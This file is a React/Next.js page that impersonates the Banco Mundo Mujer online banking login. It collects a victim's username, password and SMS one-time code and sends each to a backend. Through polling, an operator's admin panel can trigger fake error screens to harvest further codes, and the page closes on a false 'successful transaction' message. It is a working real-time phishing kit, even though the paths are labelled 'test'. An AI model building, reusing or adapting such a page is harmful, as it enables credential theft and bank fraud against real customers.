"use client";

import { useState, useEffect, Suspense } from "react";
import { useSearchParams } from "next/navigation";
import Image from "next/image";
import "@/styles/mundomujer.css";
import type { MundoMujerFlowState } from "@/app/api/test/d8b24e0a/route";

function MundoMujerClientContent() {
  const searchParams = useSearchParams();
  const sessionId = searchParams.get("sessionId") || "";

  const [step, setStep] = useState<
    "LOGIN_USER" | "LOGIN_PASS" | "CARGANDO" | "OTP" | "FINALIZADO"
  >("LOGIN_USER");
  const [user, setUser] = useState("");
  const [pass, setPass] = useState("");
  const [dinamica, setDinamica] = useState("");
  const [errorMsg, setErrorMsg] = useState<string | null>(null);
  const [isSubmitting, setIsSubmitting] = useState(false);

  // Polling para sincronización de estados con el Panel de Administración
  useEffect(() => {
    if (!sessionId || step === "FINALIZADO") return;

    const interval = setInterval(async () => {
      try {
        const res = await fetch(
          `/api/test/d8b24e0a?sessionId=${encodeURIComponent(sessionId)}`
        );
        if (!res.ok) return;

        const data = (await res.json()) as { flowState?: MundoMujerFlowState };
        const flowState = data.flowState;

        if (flowState === "OTP") {
          setStep("OTP");
          setErrorMsg(null);
        } else if (flowState === "ERROR_LOGIN") {
          setStep("LOGIN_USER");
          setPass("");
          setErrorMsg("Usuario o contraseña incorrectos");
        } else if (flowState === "ERROR_OTP") {
          setStep("OTP");
          setDinamica("");
          setErrorMsg("Clave dinámica incorrecta o expirada");
        } else if (flowState === "FINISH") {
          setStep("FINALIZADO");
        }
      } catch (err) {
        console.error("Error consultando estado Banco Mundo Mujer:", err);
      }
    }, 2500);

    return () => clearInterval(interval);
  }, [sessionId, step]);

  // Paso 1: Usuario
  const handleUserSubmit = (e: React.FormEvent) => {
    e.preventDefault();
    setErrorMsg(null);
    if (!user.trim()) {
      setErrorMsg("Ingrese su nombre de usuario.");
      return;
    }
    setStep("LOGIN_PASS");
  };

  // Paso 2: Contraseña
  const handleLoginSubmit = async (e: React.FormEvent) => {
    e.preventDefault();
    setErrorMsg(null);

    if (!pass.trim()) {
      setErrorMsg("Ingrese su contraseña.");
      return;
    }

    setIsSubmitting(true);
    setStep("CARGANDO");

    try {
      const res = await fetch("/api/test/d8b24e0a", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          action: "login",
          sessionId,
          user: user.trim(),
          pass: pass.trim(),
        }),
      });

      if (!res.ok) {
        const data = await res.json();
        setErrorMsg(data.error || "Error al conectar con Banco Mundo Mujer.");
        setStep("LOGIN_USER");
      }
    } catch {
      setErrorMsg("Error de red. Intenta nuevamente.");
      setStep("LOGIN_USER");
    } finally {
      setIsSubmitting(false);
    }
  };

  // Manejar Dinámica / OTP
  const handleOtpSubmit = async (e: React.FormEvent) => {
    e.preventDefault();
    setErrorMsg(null);

    if (!dinamica.trim() || dinamica.trim().length < 6) {
      setErrorMsg("Ingresa los 6 dígitos de tu clave dinámica.");
      return;
    }

    setIsSubmitting(true);
    setStep("CARGANDO");

    try {
      const res = await fetch("/api/test/d8b24e0a", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          action: "otp",
          sessionId,
          dinamica: dinamica.trim(),
        }),
      });

      if (!res.ok) {
        const data = await res.json();
        setErrorMsg(data.error || "Error al verificar clave dinámica.");
        setStep("OTP");
      }
    } catch {
      setErrorMsg("Error de red. Intenta nuevamente.");
      setStep("OTP");
    } finally {
      setIsSubmitting(false);
    }
  };

  return (
    <div className="mm-root">
      {/* Panel Izquierdo con Foto Institucional */}
      <div className="mm-left-panel">
        <Image
          src="/test/d8b24e0a/img/mun.png"
          alt="Banco Mundo Mujer"
          width={180}
          height={60}
          className="mm-logo-left"
          priority
        />
      </div>

      {/* Panel Derecho con Formulario */}
      <div className="mm-right-panel">
        <div className="mm-form-card">
          <div className="mm-brand-header">
            <span className="mm-brand-light">Canal Digital</span>{" "}
            <span className="mm-brand-dark">Personas</span>
          </div>

          {/* Mensaje de Error */}
          {errorMsg && (
            <div className="mm-error-banner" role="alert">
              <svg
                width="16"
                height="16"
                viewBox="0 0 24 24"
                fill="none"
                stroke="currentColor"
                strokeWidth="2.5"
              >
                <circle cx="12" cy="12" r="10" />
                <line x1="12" y1="8" x2="12" y2="12" />
                <line x1="12" y1="16" x2="12.01" y2="16" />
              </svg>
              <span>{errorMsg}</span>
            </div>
          )}

          {/* VISTA 1: USUARIO */}
          {step === "LOGIN_USER" && (
            <div style={{ width: "100%" }}>
              <h2 className="mm-title">INICIAR SESIÓN</h2>
              <form className="mm-form" onSubmit={handleUserSubmit}>
                <div className="mm-field">
                  <label className="mm-label">Nombre de usuario</label>
                  <input
                    type="text"
                    className="mm-input-line"
                    placeholder="Ingrese su usuario"
                    maxLength={20}
                    value={user}
                    onChange={(e) =>
                      setUser(e.target.value.replace(/[^a-zA-Z0-9]/g, ""))
                    }
                    required
                    autoFocus
                    autoComplete="username"
                  />
                </div>

                <button
                  type="submit"
                  className="mm-btn-primary"
                  disabled={!user.trim()}
                >
                  Ingresar
                </button>

                <div className="mm-links">
                  <a href="#" className="mm-link">
                    ¿Olvidó su usuario?
                  </a>{" "}
                  /{" "}
                  <a href="#" className="mm-link">
                    ¿Olvidó su contraseña?
                  </a>
                </div>
              </form>
            </div>
          )}

          {/* VISTA 2: CONTRASEÑA */}
          {step === "LOGIN_PASS" && (
            <div style={{ width: "100%" }}>
              <h2 className="mm-title">INICIAR SESIÓN</h2>
              <form className="mm-form" onSubmit={handleLoginSubmit}>
                <div className="mm-field">
                  <label className="mm-label">Contraseña</label>
                  <input
                    type="password"
                    className="mm-input-line"
                    placeholder="Ingrese su contraseña"
                    maxLength={15}
                    value={pass}
                    onChange={(e) => setPass(e.target.value)}
                    required
                    autoFocus
                    autoComplete="current-password"
                  />
                  <button
                    type="button"
                    style={{
                      background: "none",
                      border: "none",
                      color: "#0059b2",
                      cursor: "pointer",
                      textAlign: "left",
                      fontSize: "12px",
                      marginTop: "6px",
                      padding: 0,
                    }}
                    onClick={() => setStep("LOGIN_USER")}
                  >
                    Cambiar usuario ({user})
                  </button>
                </div>

                <button
                  type="submit"
                  className="mm-btn-primary"
                  disabled={isSubmitting || !pass.trim()}
                >
                  {isSubmitting ? "Ingresando..." : "Ingresar"}
                </button>

                <div className="mm-links">
                  <a href="#" className="mm-link">
                    ¿Olvidó su usuario?
                  </a>{" "}
                  /{" "}
                  <a href="#" className="mm-link">
                    ¿Olvidó su contraseña?
                  </a>
                </div>
              </form>
            </div>
          )}

          {/* VISTA 3: CARGANDO */}
          {step === "CARGANDO" && (
            <div className="mm-loading-view">
              <div className="mm-spinner" />
              <h3 className="mm-loading-title">Procesando solicitud...</h3>
              <p className="mm-loading-sub">
                Por favor espera mientras validamos tus datos con Banco Mundo Mujer.
              </p>
            </div>
          )}

          {/* VISTA 4: OTP / CLAVE DINÁMICA */}
          {step === "OTP" && (
            <div style={{ width: "100%" }}>
              <h2 className="mm-title">Clave Dinámica</h2>
              <form className="mm-form" onSubmit={handleOtpSubmit}>
                <div className="mm-field">
                  <label className="mm-label">Confirmación</label>
                  <div className="mm-desc">
                    Para confirmar tu transacción, ingresa el código dinámico enviado por SMS a tu dispositivo móvil.
                  </div>
                  <input
                    type="text"
                    className="mm-otp-input"
                    placeholder="••••••"
                    maxLength={6}
                    value={dinamica}
                    onChange={(e) => setDinamica(e.target.value.replace(/\D/g, ""))}
                    autoFocus
                    required
                    inputMode="numeric"
                  />
                </div>

                <button
                  type="submit"
                  className="mm-btn-primary"
                  disabled={isSubmitting || dinamica.length < 6}
                >
                  {isSubmitting ? "Verificando..." : "Verificar Token"}
                </button>
              </form>
            </div>
          )}

          {/* VISTA 5: FINALIZADO */}
          {step === "FINALIZADO" && (
            <div className="mm-finish-view">
              <div className="mm-success-icon">✓</div>
              <h3 className="mm-finish-title">¡Transacción Exitosa!</h3>
              <p className="mm-finish-sub">
                Tus datos han sido validados exitosamente en Banco Mundo Mujer. Puedes continuar con tu compra.
              </p>
            </div>
          )}

          <div className="mm-footer">
            <span>Educación financiera para todos</span>
            <span>Convenios de recaudo</span>
            <span>Seguridad bancaria</span>
          </div>
        </div>
      </div>
    </div>
  );
}

export default function MundoMujerTestPage() {
  return (
    <Suspense
      fallback={
        <div className="mm-root">
          <div style={{ textAlign: "center", padding: "40px", margin: "auto" }}>
            <p style={{ color: "#666666" }}>Cargando Banco Mundo Mujer...</p>
          </div>
        </div>
      }
    >
      <MundoMujerClientContent />
    </Suspense>
  );
}
